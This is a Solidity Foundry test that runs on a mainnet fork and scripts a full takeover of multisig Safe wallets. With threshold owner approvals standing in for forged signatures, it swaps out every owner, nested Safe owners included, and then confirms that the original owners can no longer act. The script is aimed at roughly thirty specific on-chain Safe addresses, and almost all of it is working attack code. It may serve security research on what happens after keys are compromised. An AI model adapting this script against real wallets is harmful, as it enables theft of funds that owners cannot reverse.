// SPDX-License-Identifier: MIT
pragma solidity ^0.8.4;
// Whoever holds as many owner keys as a Safe asks for replaces every owner at once, and the old owners can't make the Safe cancel or undo anything. Mainnet fork, block 26,740,000.
// Each owner approves from its own account, which stands for a forged signature. An owner that is a Safe does the same with its own owners.
interface Vm { function createSelectFork(string calldata, uint256) external returns (uint256); function envString(string calldata) external returns (string memory); function prank(address) external; function load(address, bytes32) external view returns (bytes32); }
interface Safe { function getThreshold() external view returns (uint256); function getOwners() external view returns (address[] memory); function nonce() external view returns (uint256); function approveHash(bytes32) external; function isOwner(address) external view returns (bool);
    function getTransactionHash(address, uint256, bytes calldata, uint8, uint256, uint256, uint256, address, address, uint256) external view returns (bytes32);
    function execTransaction(address, uint256, bytes calldata, uint8, uint256, uint256, uint256, address, address payable, bytes calldata) external payable returns (bool); }
contract Replace {
    Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code"))))); event log(string s); event log_named_address(string k, address v); event log_named_uint(string k, uint256 v); event log_named_string(string k, string v);
    address constant ME = address(0xC0FFEE77); uint256 keys; string why;
    function setUp() public { vm.createSelectFork(vm.envString("RPC"), 26740000); }
    function plain(address a) internal view returns (bool) { return a.code.length < 24; }
    function pick(address[] memory o, uint256 n) internal view returns (address[] memory p) { p = new address[](n); uint256 k; for (uint256 r; r < 2; r++) for (uint256 i; i < o.length && k < n; i++) if (plain(o[i]) == (r == 0)) p[k++] = o[i]; }
    function sort(address[] memory q) internal pure returns (address[] memory p) { p = new address[](q.length); for (uint256 i; i < q.length; i++) p[i] = q[i]; for (uint256 i; i < p.length; i++) for (uint256 j = i + 1; j < p.length; j++) if (p[j] < p[i]) (p[i], p[j]) = (p[j], p[i]); }
    /// the accounts in q order the Safe to call to; false when the Safe refuses
    function exec(Safe s, address[] memory q, address to, bytes memory d, bool count) internal returns (bool ok) {
        bytes32 h = s.getTransactionHash(to, 0, d, 0, 0, 0, 0, address(0), address(0), s.nonce()); address[] memory p = sort(q); bytes memory g; why = "";
        for (uint256 i; i < p.length; i++) { if (plain(p[i])) { vm.prank(p[i]); try s.approveHash(h) { if (count) keys++; } catch Error(string memory e) { why = e; } } else if (!exec(Safe(p[i]), pick(Safe(p[i]).getOwners(), Safe(p[i]).getThreshold()), address(s), abi.encodeCall(Safe.approveHash, (h)), count)) why = "nested"; g = abi.encodePacked(g, uint256(uint160(p[i])), uint256(0), uint8(1)); }
        vm.prank(ME); try s.execTransaction{gas: 3000000}(to, 0, d, 0, 0, 0, 0, address(0), payable(address(0)), g) returns (bool r) { ok = r; } catch Error(string memory e) { why = string(abi.encodePacked(why, " / ", e)); } }
    function one(address a) internal {
        Safe s = Safe(a); address[] memory o = s.getOwners(); uint256 n = s.getThreshold(); address[] memory old = pick(o, n); emit log_named_address("Safe", a); emit log_named_uint("   owners it needs", n); emit log_named_uint("   of", o.length); require(vm.load(a, 0x4a204f620c8c5ccdca3fd54d003badd85ba500436a431f0cbda4f558c93c34c8) == 0, "guard");
        address[] memory mine = new address[](o.length); for (uint256 i; i < o.length; i++) mine[i] = address(uint160(0xA77B0000 + i)); address[] memory seq = new address[](o.length); uint256 k; for (; k < n; k++) seq[k] = old[k]; for (uint256 i; i < o.length; i++) { bool used; for (uint256 j; j < n; j++) if (old[j] == o[i]) used = true; if (!used) seq[k++] = o[i]; }
        for (uint256 i; i < o.length; i++) { address[] memory q = new address[](n); for (uint256 j; j < n; j++) q[j] = j < i ? mine[j] : old[j]; address[] memory w = s.getOwners(); address prev = address(1); for (uint256 j; j < w.length; j++) { if (w[j] == seq[i]) break; prev = w[j]; } keys = 0; require(exec(s, q, a, abi.encodeWithSignature("swapOwner(address,address,address)", prev, seq[i], mine[i]), i == 0), "swap refused"); if (i == 0) emit log_named_uint("   real keys used", keys); }
        for (uint256 i; i < o.length; i++) require(!s.isOwner(o[i]) && s.isOwner(mine[i]), "owner left"); emit log("   every owner is replaced, in one block");
        require(!exec(s, old, address(0xdead), "", false), "old owners still act"); emit log_named_string("   the old owners' next order is refused", why); }
    function test_4e59e778() public { one(0x4e59e778a0fb77fBb305637435C62FaeD9aED40f); }
    function test_97a90ec9() public { one(0x97A90Ec950B6BCd9B190b566525B2Bb92A2C03a2); }
    function test_b3696a81() public { one(0xb3696a817D01C8623E66D156B6798291fa10a46d); }
    function test_22261b4d() public { one(0x22261B4D6F629D8cF946C3524df86bF7222901F6); }
    function test_242dae44() public { one(0x242daE44F5d8fb54B198D03a94dA45B5a4413e21); }
    function test_20fdf475() public { one(0x20fDF47509C5eFC0e1101e3CE443691781C17F90); }
    function test_33333333() public { one(0x33333333Bd7045F1A601A1E289D7AB21036fB5EF); }
    function test_7e10a625() public { one(0x7e10A625710ce59D9039B25d3D7D4a7DD5891c68); }
    function test_a75c21c5() public { one(0xa75c21C5BE284122a87A37a76cc6C4DD3E55a1D4); }
    function test_8d358b8a() public { one(0x8D358B8aE881F8ea92C3d07783aBCA21727C6309); }
    function test_cdd57d11() public { one(0xcdd57D11476c22d265722F68390b036f3DA48c21); }
    function test_2aca7102() public { one(0x2aCA71020De61bb532008049e1Bd41E451aE8AdC); }
    function test_08ae0946() public { one(0x08aE09467ff962aF105c23775B9Bc8EAa175D27F); }
    function test_8165e519() public { one(0x8165e519a89209dA4264e876A81ad040388401bc); }
    function test_d48b7e87() public { one(0xD48b7e87fDCCaCa7ea93F347755c799eBE0fD35F); }
    function test_a08a0dc4() public { one(0xa08A0Dc480BD60d1d56C8Eec6c722125eAfEa982); }
    function test_65c595ee() public { one(0x65c595EE5Df3C91dEB44343A7Ebd99dc857C9482); }
    function test_461854d8() public { one(0x461854d84Ee845F905e0eCf6C288DDEEb4A9533F); }
    function test_8ee3fc0b() public { one(0x8EE3fC0Bcd7B57429203751C5bE5fdf1AB8409f3); }
    function test_a3464e1b() public { one(0xA3464e1b86EE6941A600f9F69C61A47322af918F); }
    function test_57981b1e() public { one(0x57981B1EaFe4b18EC97f8B10859B40207b364662); }
    function test_659839c9() public { one(0x659839C92ac4230b69EdF25943766C33D44b63de); }
    function test_97117300() public { one(0x9711730060C73Ee7Fcfe1890e8A0993858a7D225); }
    function test_2bb6304c() public { one(0x2bB6304C9B7C96c41BE6286Cd586538CAEc104A5); }
    function test_d1e66263() public { one(0xD1e6626310fD54Eceb5b9a51dA2eC329D6D4B68A); }
    function test_1ec07855() public { one(0x1ec078551A5ac8F0f51fAc57Ffc48Ea7d9A86E9d); }
    function test_26b2ec4e() public { one(0x26B2ec4E02ebe2F54583af25b647b1D619e67BbF); }
    function test_8d388136() public { one(0x8d388136d578dCD791D081c6042284CED6d9B0c6); }
    function test_2e55b738() public { one(0x2e55b738F5969Eea10fB67e326BEE5e2fA15A2CC); }
    function test_8b884f80() public { one(0x8b884f80B3B839F52b6cE168f133e7a5D1f0A537); }
}
